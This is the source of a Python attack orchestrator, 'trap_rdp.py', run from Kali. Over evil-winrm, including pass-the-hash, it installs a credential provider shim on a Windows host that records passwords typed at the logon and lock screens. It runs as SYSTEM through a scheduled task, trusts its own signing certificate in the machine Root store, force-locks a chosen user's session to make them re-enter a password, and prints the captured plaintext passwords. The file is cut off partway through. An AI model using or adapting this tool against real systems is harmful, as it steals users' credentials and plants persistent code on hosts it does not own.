#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""trap_rdp: the orchestrator of the password credential provider shim (MITRE T1556) run from Kali.

Usage (from this directory):

    python3 trap_rdp.py -h HOST -u USER -p 'PASS' -d DOM <command> [args]
    python3 trap_rdp.py -h HOST -u USER --hash NTHASH -d DOM <command> [args]

The shim replaces the password credential provider of the host and logs the
credentials typed at the logon and lock screens. Deploy and rollback run as SYSTEM
through the scheduled task HealthChk.

Transport: evil-winrm (WinRM 5985), one session per group of commands. Every command
is a single line. The first output line of a child "powershell -Command" is lost by
the transport, so such commands start with a dummy Write-Output 'START' and tag
their data ('FILES|', 'TASKQ|', ...). Anything that was not read is never treated as
"absent" or "empty".
"""

import argparse
import hashlib
import os
import re
import subprocess
import sys
import textwrap
import time
import traceback

ANSI_RE = re.compile(r'\x1b\[[0-9;]*m')
SCRIPT_PATH = os.path.realpath(__file__)
KALI_DIR = os.path.dirname(SCRIPT_PATH)            # .../scripts/trap_rdp
SCRIPTS_DIR = os.path.dirname(KALI_DIR)            # .../scripts

REG_INPROC = ('HKLM\\SOFTWARE\\Classes\\CLSID\\'
              '{60b78e88-ead8-445c-9cfd-0b87f74ea6cd}\\InprocServer32')
REG_RDPTCP = ('HKLM\\SYSTEM\\CurrentControlSet\\Control\\'
              'Terminal Server\\WinStations\\RDP-Tcp')
REG_QUERY_INPROC = f'reg query "{REG_INPROC}" /ve'     # value as stored (unexpanded) + type

# The task always names the mode: both host scripts default to DryRun.
SCHTASKS_DEPLOY = (
    'schtasks /delete /tn HealthChk /f 2>$null; '
    'schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy '
    'Bypass -File C:/Windows/Temp/cp_mode3c.ps1 -Mode Install" /sc once /st 23:59 /ru SYSTEM /f; '
    'schtasks /run /tn HealthChk'
)
SCHTASKS_ROLLBACK = (
    'schtasks /create /tn HealthChk /tr "powershell -NoProfile -ExecutionPolicy '
    'Bypass -File C:/Windows/Temp/cp_rollback_all.ps1 -Mode Rollback" /sc once /st 23:59 /ru SYSTEM /f; '
    'schtasks /run /tn HealthChk'
)

# --- everything the tool leaves on the host ------------------------------------
TEMP_DIR = 'C:\\Windows\\Temp'
SYS32_DIR = 'C:\\Windows\\System32'
ARTIFACT_TEMP = (
    'cp.log', 'cp_real.txt', 'cp_inproc_backup.txt', 'cp_acl_backup.txt',
    'cp_owner_backup.txt', 'cp_nla_backup.txt', 'cp3c_out.txt', 'cp_rb_out.txt',
    'cp_prov_backup.txt', 'cp_ctl.ps1', 'cp_mode2.ps1', 'cp_mode3.ps1',
    'cp_mode3b.ps1', 'cp_mode3c.ps1', 'cp_signed.ps1', 'cp_diag.ps1',
    'capi_diag.ps1', 'cplog.dll', 'cplog_signed.dll', 'cplog2_signed.dll',
    'cp.crt', 'kes_logs.ps1', 'cp_rollback_all.ps1',
    'cp3c_out.txt.tmp', 'cp_rb_out.txt.tmp',   # reports are written to a temp file and moved
)
ARTIFACT_SYSTEM32 = ('cplog.dll', 'cplog2.dll')
ARTIFACT_FILES = tuple(f'{TEMP_DIR}\\{name}' for name in ARTIFACT_TEMP) + \
    tuple(f'{SYS32_DIR}\\{name}' for name in ARTIFACT_SYSTEM32)
ARTIFACT_TASKS = ('HealthChk', 'SysLock')

CP_LOG = f'{TEMP_DIR}\\cp.log'
SHIM_DLL = f'{SYS32_DIR}\\cplog2.dll'
BACKUP_VALUE = f'{TEMP_DIR}\\cp_real.txt'       # line 1: load path for the shim,
BACKUP_OWNER = f'{TEMP_DIR}\\cp_owner_backup.txt'  # line 2: type, line 3: original value
BACKUP_ACL = f'{TEMP_DIR}\\cp_acl_backup.txt'  # full SDDL before the install
BACKUPS = (BACKUP_VALUE, BACKUP_OWNER, BACKUP_ACL)
DEPLOY_REPORT = f'{TEMP_DIR}\\cp3c_out.txt'
ROLLBACK_REPORT = f'{TEMP_DIR}\\cp_rb_out.txt'
TRAP_UPLOADS = (f'{TEMP_DIR}\\cplog2_signed.dll', f'{TEMP_DIR}\\cp_mode3c.ps1')
ROLLBACK_SCRIPT = f'{TEMP_DIR}\\cp_rollback_all.ps1'
# While any cplog*.dll is on disk, cp_real.txt must stay: the loaded shim needs it to
# load the real provider, otherwise it recurses inside LogonUI and breaks the logon screen.
CPLOG_DLLS = tuple(path for path in ARTIFACT_FILES
                   if re.search(r'\\cplog[^\\]*\.dll$', path, re.I))
# While the trap is installed (key points at the shim or was not read) a rollback
# must not remove what the next rollback and cp-log need.
LIVE_TRAP_KEEP = BACKUPS + (CP_LOG,)
# What stays on the host after cp-trap: the shim, the three backups and (after a logon) cp.log.
TRAP_RESIDUE = (SHIM_DLL,) + BACKUPS + (CP_LOG,)

# Expected state of the key after a rollback when there are no backups.
FACTORY_VALUE = '%SystemRoot%\\system32\\credprovs.dll'
FACTORY_KIND = 'REG_EXPAND_SZ'
FACTORY_OWNER = 'NT SERVICE\\TrustedInstaller'
TI_SID = 'S-1-5-80-956008885-3418522649-1831038044-1853292631-2271478464'
OWNER_NAMES = {                                       # owner name (Get-Acl .Owner) -> SID
    FACTORY_OWNER: TI_SID,
    'NT AUTHORITY\\SYSTEM': 'S-1-5-18',
    'BUILTIN\\Administrators': 'S-1-5-32-544',
}
SID_NAMES = {sid: name for name, sid in OWNER_NAMES.items()}      # SID -> name
SID_ALIASES = {'SY': 'S-1-5-18', 'BA': 'S-1-5-32-544'}           # SDDL aliases -> SID
# Signature of the install in the DACL: SYSTEM FullControl without inheritance.
# ACEs are normalised without the 'A' (see sddl_aces), so the type is optional here.
DEPLOY_ACE = re.compile(r'^\((?:A)?;;(?:KA|FA|GA);;;(?:SY|S-1-5-18)\)$', re.I)
# ACE of an SDDL string: (type;flags;rights;guid;inherit-guid;sid)
ACE_FIELDS = re.compile(r'^\([A-Z]*;([A-Z]*);[A-Z0-9]*;[A-Z0-9-]*;[A-Z0-9-]*;([^;()]*)\)$', re.I)
SYSTEM_SIDS = ('SY', 'S-1-5-18')
ACE_SYSTEM_READ = '(;;KR;;;SY)'                    # plain read entry of SYSTEM (no IO)
ACE_SYSTEM_READ_INHERIT = '(;CIIO;GR;;;SY)'        # inheritable read entry of SYSTEM

# Signing certificate of the tool: the rollback removes it from LocalMachine\Root and
# LocalMachine\TrustedPublisher; the orchestrator checks both stores itself.
TOOL_CERT = '3A79F79E328A2E3804FDE8837B31F6F6FC28BCCD'

REPORT_WAIT = 40        # seconds to wait for the report of the SYSTEM task
REPORT_POLL = 2         # seconds between the polls

CFG = {'host': '', 'login': '', 'pw': '', 'nthash': '', 'timeout': 120, 'debug': False,
       'rc': 0,        # exit code of the last evil-winrm session (not 0 = no answer)
       'command': '', 'argument': '', 'step': 0,
       # one run: when it started, how many sessions and commands, how many unanswered
       'stats': {'started': 0.0, 'sessions': 0, 'commands': 0, 'failed': 0}}
COMMANDS = ('cp-trap', 'cp-force', 'cp-log', 'cp-rollback', 'sessions')

USAGE = r"""usage: python3 trap_rdp.py -h HOST -u USER (-p PASS | --hash NTHASH) [-d DOM] <command> [args]

commands
  cp-trap                 install the trap: the password credential provider is replaced
                          with a shim DLL that logs the credentials typed at the logon and
                          lock screens
  cp-force DOMAIN\user    lock the Active session of a user: on return they must type
                          their password (the session is found by the account name only)
  cp-log                  show the captured logons: domain\user, password, how it was typed
  cp-rollback             restore the provider key (value, type, owner, DACL) and remove the
                          shim, the backups, cp.log, the tasks and the tool certificate.
                          It DELETES cp.log: read it first with cp-log
  sessions                list the sessions (ID, state) and say which of them cp-force can lock

options
  -h, --host HOST         target host (IP)
  -u, --user USER         operator account (local administrator on the host)
  -p, --password PASS     password
      --hash NTHASH       NT hash instead of the password (32 hexadecimal digits)
  -d, --domain DOM        domain (optional; empty for a local account)
      --timeout SECONDS   limit of one remote session (default 120)
      --debug             transparent mode: a "[debug]" line for every step (the commands
                          sent to the host, the raw answers, the reasons of the decisions,
                          the timings). The rest of the output does not change
      --log-dir DIR       write the log of this run to DIR/<date>_<time>_<host>_<command>.log
                          (a header, the output of the terminal, a footer; mode 0600)
      --help              this help
  Options go before the command: everything after the command is its argument.

exit codes
  The last line of every command is "==> <state> (rc=N)": it says in what state the host is.

  every command
    rc=0     the command did what it was asked for
    rc=1     the command did not reach its goal: the last line and the [-] and [!] lines say
             why and what to do next. Also when there is no connection to the host, evil-winrm
             is missing on Kali or a file of the tool is missing. TOOL ERROR = a crash inside
             the tool: run again with --debug
    rc=2     usage error: an option is missing or wrong or stands after the command, the
             command is unknown, cp-force got no user, the log folder cannot be created.
             Nothing was sent to the host
    rc=130   interrupted with Ctrl+C: the state of the host is not confirmed, the last line
             says what to do (in doubt run cp-rollback: it is safe at any time)

  sessions     rc=0   the sessions are listed (also when there are none)
  cp-log       rc=0   the logons are listed (also when there are none)
  cp-force     rc=0   the session is locked: the user types the password on return - cp-log
               rc=2   the session is disconnected, there is nothing to lock. Nothing was changed
               rc=1   no session of this user on the host, or the lock was not confirmed
  cp-trap      rc=0   the trap is installed and verified: wait for a NEW logon, then cp-log.
                      [!] lines name what could not be verified, the last line says it
               rc=3   the trap was already installed: nothing was changed (cp-log, cp-rollback)
               rc=1   the trap is not installed, or it is not verified, or leftovers stay.
                      The last line says which:
                        Host: nothing was changed              the host is untouched: retry
                        Host: the key was not changed          only backups are left: cp-rollback
                        Host: cp-rollback is REQUIRED          the key may be changed: cp-rollback
                        Host: the state of the key is UNKNOWN  cp-rollback now
                        Host: restored by the automatic rollback     retry cp-trap
                        Host: NOT restored by the automatic rollback  cp-rollback now
                        TRAP INSTALLED, CLEANUP INCOMPLETE   the trap works: fix the marked lines
  cp-rollback  rc=0   complete: the key is restored, no file, task or certificate of the tool
                      is left
               rc=1   incomplete, not done or not started: the [-] and [!] lines say what is
                      left and what to do (mostly: run cp-rollback again)
"""


# --- output --------------------------------------------------------------------
# One run: the header line, the warnings (printed the moment they are known), titled
# blocks, "Next", and one last line "==> <state> (rc=N)". Plain ASCII, at most WIDTH
# columns: the output survives any encoding, tee and the evidence log.
#   [+] a check passed     [-] a check failed: something must be fixed
#   [!] a warning, or an item that could not be checked     [i] a fact
# --debug adds lines that start with "[debug] " for every step: the output without
# them is exactly the output without --debug. --log-dir writes the same lines into a
# file: a header, the output of the terminal, a footer.

WIDTH = 100            # columns of the output
LABELS = 15            # width of the label column of a checklist
_status = 0            # length of the live status line on the terminal (0 = none)
_blank = False         # the last line printed was empty
DEBUG = '[debug] '     # start of every line of the transparent mode
DEBUG_AT = len(DEBUG) + 9      # column where the text of a debug line continues
DEBUG_REST = '[debug]' + ' ' * (DEBUG_AT - 7)   # start of such a continued line
LOG = None             # file of the log of this run (None = there is no log)
LOG_PATH = ''          # its path


def ascii_(text):
    """Printable ASCII only: any other character becomes its code in 4 hex digits
    (<0001>, <044E>): two digits would read like one byte."""
    return ''.join(ch if 32 <= ord(ch) < 127 else f'<{ord(ch):04X}>' for ch in str(text))


def mask_cap(line):
    """A line of the raw log of the shim without its passwords: a value is replaced by
    its length (cp-log shows the passwords themselves)."""
    def hide(match):
        value = match.group(2)
        if value == '<empty>':
            return match.group(1) + value
        return match.group(1) + f"<{'blob' if value.startswith('@@D') else 'PW'} len={len(value)}>"
    return re.sub(r'(CAP\|(?:typed|pass-submit|pass)\|)(.*)', hide, line)


def clear_status():
    """The live status line of a terminal is overwritten by the next line."""
    global _status
    if _status:
        sys.stdout.write('\r' + ' ' * _status + '\r')
        _status = 0


def log_line(text=''):
    """One line of the output into the log. A dead log must not stop the tool: on the
    first error the log is switched off and said so once."""
    global LOG
    if LOG is None:
        return
    try:
        LOG.write(text + '\n')
        LOG.flush()
    except (OSError, ValueError) as exc:
        LOG = None
        failure(f"LOG LOST: {LOG_PATH} is not written anymore ({ascii_(exc)}). The run goes on.")


def emit(text=''):
    """One line of the output; the live status line of a terminal is cleared first, and
    two empty lines never follow each other."""
    global _blank
    clear_status()
    if not text and _blank:
        return
    log_line(text)
    print(text)
    _blank = not text


def dbg(text):
    r"""One record of the transparent mode. Every line starts with "[debug] ", the first
    one carries the time; a long line continues behind the text of the first one. Every
    line starts with "[debug]": grep -v '^\[debug\]' gives exactly the output without
    --debug (the lines are no output of the run: its empty-line bookkeeping is not
    touched)."""
    if not CFG['debug']:
        return
    clear_status()
    for line in str(text).split('\n'):
        parts = textwrap.wrap(ascii_(line), width=WIDTH - DEBUG_AT, break_long_words=True,
                              break_on_hyphens=False) if line.strip() else []
        for n, part in enumerate(parts):
            out = f"{DEBUG}{time.strftime('%H:%M:%S')} {part}" if n == 0 else DEBUG_REST + part
            log_line(out)
            print(out)


def status(text, step=True):
    """One live line while the tool works - on a terminal only, never in a file or a
    pipe. In the transparent mode the same text names the step (step=False: a part of
    the current step, shown on the terminal only)."""
    global _status
    if step:
        CFG['step'] = CFG.get('step', 0) + 1
        dbg(f"step {CFG['step']}: {text}")
    if not sys.stdout.isatty():
        return
    sys.stdout.write('\r' + ' ' * _status + '\r')
    _status = len(text)
    sys.stdout.write(text)
    sys.stdout.flush()


def fit(text, first='', rest=''):
    """The text after 'first'; a line that does not fit continues after 'rest'. A word that
    is longer than the line (a long path) is cut too: no line is wider than WIDTH."""
    return textwrap.wrap(text, width=WIDTH, initial_indent=first, subsequent_indent=rest,
                         break_long_words=True, break_on_hyphens=False) or [first.rstrip()]


def say(text='', first='', rest=''):
    for line in fit(text, first, rest):
        emit(line.rstrip())


def gap():
    """One empty line (never two)."""
    emit()


def head(command, argument=''):
    """First line of a run: what runs, where, as who. Then the log file, if there is one."""
    say(f"{command}{' ' + argument if argument else ''} on {CFG['host']} as {CFG['login']}")
    dbg("evil-winrm session by " + ('NT hash' if CFG['nthash'] else 'password')
        + f", timeout {CFG['timeout']} s")
    if LOG_PATH:
        mark, note = ('!', ' - the file keeps the passwords in plain text (mode 0600)') \
            if command == 'cp-log' else ('i', '')
        if len(f"  [{mark}] Log: {LOG_PATH}{note}") <= WIDTH:
            marked(mark, f"Log: {LOG_PATH}{note}")
        else:
            # The path does not fit behind the label: it gets lines of its own, so that it
            # stays whole whenever it can.
            marked(mark, "Log:")
            say(LOG_PATH, first='      ', rest='      ')
            if note:
                say(note[3:], first='      - ', rest='      ')
    gap()


def title(text):
    """The state of the host in one line."""
    gap()
    say(text, rest='    ')


def block(name):
    gap()
    emit(name)


def column(label, text, width, indent='  '):
    """A line of a block: the label keeps its column, long text continues behind it."""
    say(text, first=f"{indent}{label:<{width}}", rest=' ' * (len(indent) + width))


def kv(label, text):
    column(label, text, 9)


def check(mark, label, text):
    column(f"[{mark}] {label}", text, LABELS + 4)


def marked(mark, text):
    say(text, first=f"  [{mark}] ", rest='      ')


def warning(first, more=''):
    """A warning: printed the moment it is known, so that it is read first."""
    say(first, first='[!] ', rest='    ')
    if more:
        say(more, first='    ', rest='    ')


def failure(first, more=''):
    say(first, first='[-] ', rest='    ')
    if more:
        say(more, first='    ', rest='    ')


def next_steps(*items):
    """'Next' as numbered steps."""
    block('Next')
    for n, item in enumerate(items, 1):
        say(item, first=f"  {n}. ", rest='     ')


def next_lines(*items):
    """'Next' as alternatives, one per line."""
    block('Next')
    for item in items:
        say(item, first='  ', rest='    ')


def next_pairs(*pairs):
    """'Next' as 'what - command' pairs."""
    block('Next')
    for label, command in pairs:
        column(label, command, 29)


def final(msg):
    """The last line of the run: the state of the host and what to do next."""
    st = CFG['stats']
    dbg(f"summary: {round(time.time() - st['started'])} s, {plural(st['sessions'], 'session')}, "
        f"{plural(st['commands'], 'command')}, {plural(st['failed'], 'session')} without an answer")
    gap()
    say(msg, first='==> ', rest='    ')


def plural(count, word):
    """'1 file' / '2 files'."""
    return f"{count} {word}" + ('' if count == 1 else 's')


def base(path):
    """File name of a path of the host (the tool runs on Kali: os.path sees no backslash)."""
    return path.replace('/', chr(92)).rsplit(chr(92), 1)[-1]


def die(msg, code=2):
    """The command cannot start (usage error) or cannot go on: the last line says it."""
    if code == 2:
        failure(msg)
        final("USAGE ERROR - NOTHING WAS SENT TO THE HOST (rc=2). See --help.")
    else:
        final(f"NOT DONE (rc={code}). {msg}")
    sys.exit(code)


def tool_hashes():
    """sha256 of the files of the tool - what can go to the host."""
    files = ((SCRIPT_PATH, 'trap_rdp.py'),
             (os.path.join(KALI_DIR, 'cp', 'cplog2_signed.dll'), 'cplog2_signed.dll'),
             (os.path.join(SCRIPTS_DIR, 'cp_mode3c.ps1'), 'cp_mode3c.ps1'),
             (os.path.join(SCRIPTS_DIR, 'cp_rollback_all.ps1'), 'cp_rollback_all.ps1'))
    result = []
    for path, name in files:
        try:
            with open(path, 'rb') as fh:
                result.append((name, hashlib.sha256(fh.read()).hexdigest()))
        except OSError:
            result.append((name, 'missing on Kali'))
    return result


def log_start(folder, argument=''):
    """Open the log of this run: a new file that only its owner can read. A log that
    cannot be created stops the run before anything is sent to the host."""
    global LOG, LOG_PATH
    folder = os.path.expanduser(folder)       # said to the operator as it was given
    created = None
    try:
        os.makedirs(folder, mode=0o700, exist_ok=True)
        name = log_name(folder, argument)
        for n in range(100):               # a name that exists is never overwritten: _2, _3, ...
            created = name if n == 0 else f"{name[:-4]}_{n + 1}.log"
            try:
                fd = os.open(created, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
                break
            except FileExistsError:
                pass
        else:
            raise FileExistsError(f'{name} and _2 .. _99 exist')
        # UTF-8: the file keeps the characters of the host exactly as the terminal shows
        # them (a password, an account name); the lines of --debug are ASCII by themselves
        LOG = os.fdopen(fd, 'w', encoding='utf-8', errors='backslashreplace', newline='\n')
        LOG.write('\n'.join([
            '# trap_rdp.py - log of one run. The body is exactly the terminal output.',
            f"# started (Kali): {time.strftime('%Y-%m-%d %H:%M:%S %z')}",
            f"# host: {CFG['host']}    user: {CFG['login']}    "
            f"auth: {'NT hash' if CFG['nthash'] else 'password'}",
            f"# command: {' '.join([CFG['command']] + ([argument] if argument else []))}    "
            f"options: debug={'on' if CFG['debug'] else 'off'}, timeout={CFG['timeout']} s",
            '# sha256 of the files of the tool:',
        ] + [f'#   {name:<22} {digest}' for name, digest in tool_hashes()] + [
            '# No footer at the end of this file = the run did not end normally: the log '
            'is incomplete.',
        ]) + '\n')
        LOG.flush()
    except OSError as exc:
        if LOG is not None:
            LOG.close()
            LOG = None
        if created:
            try:
                os.remove(created)
            except OSError:
                pass
        die(f"the log cannot be created in {folder}: {ascii_(exc)}")
    LOG_PATH = created


def log_name(folder, argument):
    """<date>_<time>_<host>_<command>[_<account>].log - every part is one plain word."""
    def clean(text):
        text = re.sub(r'_{2,}', '_', re.sub(r'[^A-Za-z0-9.-]', '_', text))
        return re.sub(r'\.{2,}', '.', text)[:40]
    name = f"{time.strftime('%Y%m%d_%H%M%S')}_{clean(CFG['host'])}_{clean(CFG['command'])}"
    if argument:
        name += '_' + clean(argument.rsplit('\\', 1)[-1])
    return os.path.join(folder, name + '.log')


def log_end(code, argument=''):
    """The footer of the log: its absence means that the run did not end normally."""
    global LOG
    if LOG is None:
        return
    try:
        LOG.write(f"# end: host {CFG['host']}    command: "
                  f"{' '.join([CFG['command']] + ([argument] if argument else []))}    rc={code}    "
                  f"duration {time.time() - CFG['stats']['started']:.1f} s    "
                  f"ended (Kali) {time.strftime('%Y-%m-%d %H:%M:%S')}\n")
        LOG.flush()
        LOG.close()
    except (OSError, ValueError):
        pass
    LOG = None
    if not os.path.exists(LOG_PATH):
        warning(f"LOG LOST: the log file was deleted during the run: {LOG_PATH}")


# --- transport ----------------------------------------------------------------

_WINRM_NOISE = (
    'evil-winrm shell', 'warning: remote path', 'data: for more information',
    'info: establishing connection', 'info: exiting with code', 'info: uploading',
    'progress:', 'bytes copied', 'info: upload successful', 'data: ', 'info: welcome',
)


def strip_ansi(text):
    return ANSI_RE.sub('', text)


def _best_decode(raw):
    """The answer of evil-winrm as text: UTF-8 first, then the Cyrillic codepages
    (a host with a Russian console can send CP866/CP1251 bytes)."""
    if isinstance(raw, str):
        return raw
    for enc in ('utf-8', 'cp866', 'cp1251'):
        try:
            return raw.decode(enc)
        except UnicodeDecodeError:
            continue
    return raw.decode('utf-8', 'replace')


def _recover_cp866(text):
    """A Russian host sends its localized output as CP866 bytes, which arrive decoded
    as CP1251 (a mix of Latin-1 and Cyrillic characters). When the whole answer
    re-encoded CP1251 -> CP866 shows a known Russian word, the recovered text
    replaces the original; an English host and an already correct text stay as
    they are."""
    try:
        fixed = text.encode('cp1251').decode('cp866')
    except (UnicodeEncodeError, UnicodeDecodeError):
        return text
    low = fixed.lower()
    known = ('по умолчанию', 'пользовател', 'активно', 'успешно', 'операция успешно')
    return fixed if any(word in low for word in known) else text


def readable(text):
    """Output of evil-winrm without its banner and progress lines."""
    lines = []
    for ln in strip_ansi(text).splitlines():
        t = ln.strip()
        if t and not any(p in t.lower() for p in _WINRM_NOISE):
            lines.append(t)
    return '\n'.join(lines)


def grep_count(text, pattern):
    return sum(1 for line in text.splitlines() if re.search(pattern, line, re.I))


def winrm(cmds):
    """Run the commands in one evil-winrm session (one command per stdin line).
    Returns stdout without ANSI codes; a non-zero rc of evil-winrm is reported in the
    output (the answer is still returned: it can hold a part of the result)."""
    st = CFG['stats']
    st['sessions'] += 1
    st['commands'] += len(cmds)
    dbg(f"session {st['sessions']}: {plural(len(cmds), 'command')}")
    for i, cmd in enumerate(cmds, 1):
        dbg(f"  cmd {i}/{len(cmds)}: {cmd}")
    t0 = time.time()
    argv = ['evil-winrm', '-i', CFG['host'], '-u', CFG['login']]
    argv += ['-H', CFG['nthash']] if CFG['nthash'] else ['-p', CFG['pw']]
    try:
        proc = subprocess.run(
            argv, input=('\n'.join(list(cmds) + ['exit']) + '\n').encode('utf-8'),
            capture_output=True, cwd=SCRIPTS_DIR, timeout=CFG['timeout'])
    except FileNotFoundError:
        die("evil-winrm is not installed on Kali (gem install evil-winrm)", 1)
    except subprocess.TimeoutExpired as exc:
        st['failed'] += 1
        failure(f"evil-winrm did not finish in {CFG['timeout']} s: the session was interrupted.",
                "Raise --timeout. The commands of the session are in the log with --debug.")
        for stream in ('stdout', 'stderr'):
            partial = getattr(exc, stream, None)
            if partial:
                if isinstance(partial, bytes):
                    partial = partial.decode('utf-8', 'replace')
                dbg(f"  partial {stream} after the timeout:\n" + strip_ansi(partial))
        final("NOT DONE (rc=1). The state of the host is not confirmed: in doubt run "
              "cp-rollback.")
        sys.exit(1)
    CFG['rc'] = proc.returncode
    out = _recover_cp866(strip_ansi(_best_decode(proc.stdout)))
    answer = readable(out).splitlines()
    err = strip_ansi(_best_decode(proc.stderr))
    hidden = len(out.splitlines()) - len(answer)
    if proc.returncode:
        st['failed'] += 1
    dbg(f"  answer: rc={proc.returncode} in {time.time() - t0:.1f} s, "
        f"{plural(len(answer), 'line')}"
        + (f", {plural(hidden, 'banner or empty line')} not shown" if hidden else ''))
    for ln in answer:
        dbg('  | ' + mask_cap(ln))
    if proc.returncode != 0:
        for ln in err.splitlines():
            if ln.strip():
                dbg('  stderr | ' + ln.strip(' \t\x01\x02'))
        # the banner comes first in stderr: the lines that say why are at its end
        why = [ln.strip(' \t\x01\x02') for ln in (err.strip() or out.strip()).splitlines()
               if re.search(r'error|denied|refused|timed? ?out|unreachable', ln, re.I)
               and 'ruby limitation' not in ln.lower()]
        gap()
        failure("no answer of evil-winrm (rc=" + str(proc.returncode) + "): "
                  + (' | '.join(why[-3:])[:400] if why else 'no error text'))
    return out


def remote_file_size(path):
    """Size of a file on the host (None = not read, 0 = missing or empty). The answer is
    tagged SZ=: a bare number gets glued to the banner of evil-winrm."""
    out = winrm(['powershell -NoProfile -Command "Write-Output \'START\'; '
                 f'Write-Output (\'SZ=\' + (Get-Item {path} -ErrorAction SilentlyContinue).Length)"'])
    m = re.search(r'SZ=([0-9]+)', out)
    return int(m.group(1)) if m else None


def upload(local, remote):
    """Upload a file through evil-winrm and verify its size (up to 3 attempts:
    evil-winrm sometimes writes 0 bytes and still reports success)."""
    local_abs = local if os.path.isabs(local) else os.path.join(SCRIPTS_DIR, local)
    if not os.path.isfile(local_abs):
        failure(f"missing local file: {local_abs}")
        return False
    want = os.path.getsize(local_abs)
    status(f"uploading {os.path.basename(local_abs)}", step=False)
    dbg(f"  {base(remote)}: {want} bytes, up to 3 attempts")
    for attempt in (1, 2, 3):
        winrm([f'upload {local} {remote}'])
        got = remote_file_size(remote)
        if got == want:
            dbg(f"  {base(remote)}: {got} bytes on the host"
                + ('' if attempt == 1 else f' (attempt {attempt})'))
            return True
        dbg(f"  attempt {attempt}: "
            f"{'not read' if got is None else f'{got} bytes on the host'}, {want} expected"
            + (' - retrying' if attempt < 3 else ' - given up'))
    return False


# --- one-line PowerShell commands for the host ---------------------------------

def ps_quote(paths):
    """Comma-separated paths in single quotes (for -LiteralPath)."""
    return ','.join(f"'{path}'" for path in paths)


def ps_cmd(statements):
    """One-line command of a child powershell with the dummy 'START' first.
    Inside the double quotes there must be no double quote; '$' is escaped with
    a backtick because the evil-winrm session parses the line first."""
    return 'powershell -NoProfile -Command "Write-Output \'START\'; ' + '; '.join(statements) + '"'


def ps_files(paths):
    """'FILES|True,False,...' - which of the paths exist, in order."""
    return ps_cmd([f"'FILES|' + ((Test-Path -LiteralPath {ps_quote(paths)} "
                  f"-ErrorAction SilentlyContinue) -join ',')"])


def ps_remove(paths, verify):
    """Remove paths (errors are silent) and show which of verify still exist."""
    return ps_cmd([
        f"Remove-Item -LiteralPath {ps_quote(paths)} -Force -ErrorAction SilentlyContinue",
        f"'FILES|' + ((Test-Path -LiteralPath {ps_quote(verify)} "
        f"-ErrorAction SilentlyContinue) -join ',')"])


def ps_report(path):
    """Text of a report file (no file - only the dummy 'START')."""
    return ps_cmd([f"Get-Content '{path}' -ErrorAction SilentlyContinue"])


def ps_tasks(tasks, delete=False):
    """'TASKQ|name|True|False' for each task; with delete they are deleted first."""
    statements = [f"schtasks /delete /tn {task} /f 2>`$null" for task in tasks] \
        if delete else []
    statements += [f"'TASKQ|{task}|' + [bool](schtasks /query /tn {task} 2>`$null)"
                   for task in tasks]
    return ps_cmd(statements)


def ps_task_info(task):
    """Detailed listing of a task (Status, Last Run Time, Last Result)."""
    return ps_cmd([f"schtasks /query /tn {task} /fo LIST /v 2>`$null"])


PS_KEY_ACL = ps_cmd([
    f"'OWNER|' + (Get-Acl 'Registry::HKEY_LOCAL_MACHINE\\{REG_INPROC[5:]}').Owner",
    f"'SDDL|' + (Get-Acl 'Registry::HKEY_LOCAL_MACHINE\\{REG_INPROC[5:]}').Sddl"])
# Backups in Temp as tagged lines. TGTEX: does the DLL exist to which a rollback
# would point the key (line 3 of cp_real.txt, variables expanded, bare names live in
# System32). LOAD: does the file of line 1 exist - the shim hands it to LoadLibraryW as is.
PS_BACKUPS = ps_cmd([
    f"'REAL|' + ((Get-Content '{BACKUP_VALUE}' -ErrorAction SilentlyContinue) -join '|')",
    f"'OWNERB|' + ((Get-Content '{BACKUP_OWNER}' -ErrorAction SilentlyContinue) -join '|')",
    f"'ACLB|' + ((Get-Content '{BACKUP_ACL}' -ErrorAction SilentlyContinue) -join '|')",
    "try { `$r = @(Get-Content '" + BACKUP_VALUE + "' -ErrorAction SilentlyContinue); "
    "`$v = ''; if (`$r.Count -ge 3) { `$v = [string]`$r[2] } else { `$v = [string]`$r[0] }; "
    "`$p = [System.Environment]::ExpandEnvironmentVariables(`$v.Trim().Trim([char]34)); "
    "if (-not [System.IO.Path]::IsPathRooted(`$p)) { "
    "`$p = Join-Path (Join-Path `$env:SystemRoot 'System32') `$p }; "
    "'TGTEX|' + [bool](Test-Path -LiteralPath `$p -PathType Leaf -ErrorAction Stop) "
    "} catch { 'TGTEX|False' }; "
    "try { 'LOAD|' + [bool](Test-Path -LiteralPath ([string]`$r[0]).Trim().Trim([char]34) "
    "-PathType Leaf -ErrorAction Stop) } catch { 'LOAD|False' }"])
PS_HOLDER = ps_cmd(['tasklist /m cplog2.dll'])
# How many times the tool certificate is in LocalMachine\Root and \TrustedPublisher.
PS_CERT = ps_cmd([
    r"'CERT|' + (@(Get-ChildItem Cert:\LocalMachine\Root, Cert:\LocalMachine\TrustedPublisher "
    r"-ErrorAction SilentlyContinue | Where-Object { `$_.Thumbprint -eq '" + TOOL_CERT + "' }).Count)"])


def tagged(out, tag):
    """Values of the lines 'TAG|value', in order."""
    prefix = tag + '|'
    found = []
    for line in out.splitlines():
        text = line.strip(' \t\r\x01\x02')
        if text.startswith(prefix):
            found.append(text[len(prefix):].strip(' \t\r\x01\x02'))
    return found


# --- parsers: None always means "not read", never "absent" ----------------------

def parse_key_state(out):
    state = {'value': None, 'kind': None, 'owner': None, 'sddl': None}
    # reg.exe prints "(Default)" or "(<the same word in the locale of the host>)"
    m = re.search(r'^[ \t]*\((?:Default|По умолчанию)\)[ \t]+(REG_\w+)[ \t]*(.*)$', out,
                 re.M | re.I)
    if m:
        state['kind'], state['value'] = m.group(1), m.group(2).strip()
    for tag, key in (('OWNER', 'owner'), ('SDDL', 'sddl')):
        values = tagged(out, tag)
        if values:
            state[key] = values[-1]
    return state


def parse_backups(out):
    """value - lines of cp_real.txt; owner, acl - backup files; target - does the
    DLL of the backup exist; load - does the file of line 1 exist."""
    real = tagged(out, 'REAL')
    flag = {'true': True, 'false': False}
    target, load = tagged(out, 'TGTEX'), tagged(out, 'LOAD')
    return {'value': real[-1].split('|') if real else None,
            'owner': (tagged(out, 'OWNERB') or [None])[-1],
            'acl': (tagged(out, 'ACLB') or [None])[-1],
            'target': flag.get(target[-1].lower() if target else ''),
            'load': flag.get(load[-1].lower() if load else '')}


def parse_files(out, paths):
    """Which of the paths exist - by the last line FILES|. None = not read."""
    values = tagged(out, 'FILES')
    if not values:
        return None
    flags = [flag.strip().lower() for flag in values[-1].split(',')]
    if len(flags) != len(paths):
        return None
